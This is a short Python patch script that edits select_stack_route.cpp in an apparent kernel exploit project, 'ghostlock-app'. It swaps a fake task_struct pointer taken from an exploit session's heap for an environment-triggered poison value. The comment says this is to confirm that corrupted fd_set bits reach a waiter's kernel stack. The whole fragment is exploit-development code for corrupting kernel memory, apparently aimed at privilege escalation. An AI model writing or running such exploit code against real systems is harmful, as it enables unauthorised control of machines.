p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

old = nl.join([
    "                {8, (session::g_exploit_session.heap.current.fake_task), \"task\"},",
])
assert old in s, "task word not found"

new = nl.join([
    "                /* GLK_POISON poisons waiter->task (0x30, inside the stamped",
    "                 * window): the chain dereferences it as a task_struct, so a",
    "                 * fault proves the fd_set bits really reach the waiter's",
    "                 * kernel stack.  A stale env with no code behind it proves",
    "                 * nothing, which is why this knob lives in the table. */",
    "                {8, (std::getenv(\"GLK_POISON\") != nullptr",
    "                         ? 0xdead0000dead0000ULL",
    "                         : static_cast<uint64_t>(",
    "                                   session::g_exploit_session.heap.current.fake_task)),",
    "                 \"task\"},",
])
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='').write(s)
print("GLK_POISON implemented in the current table")
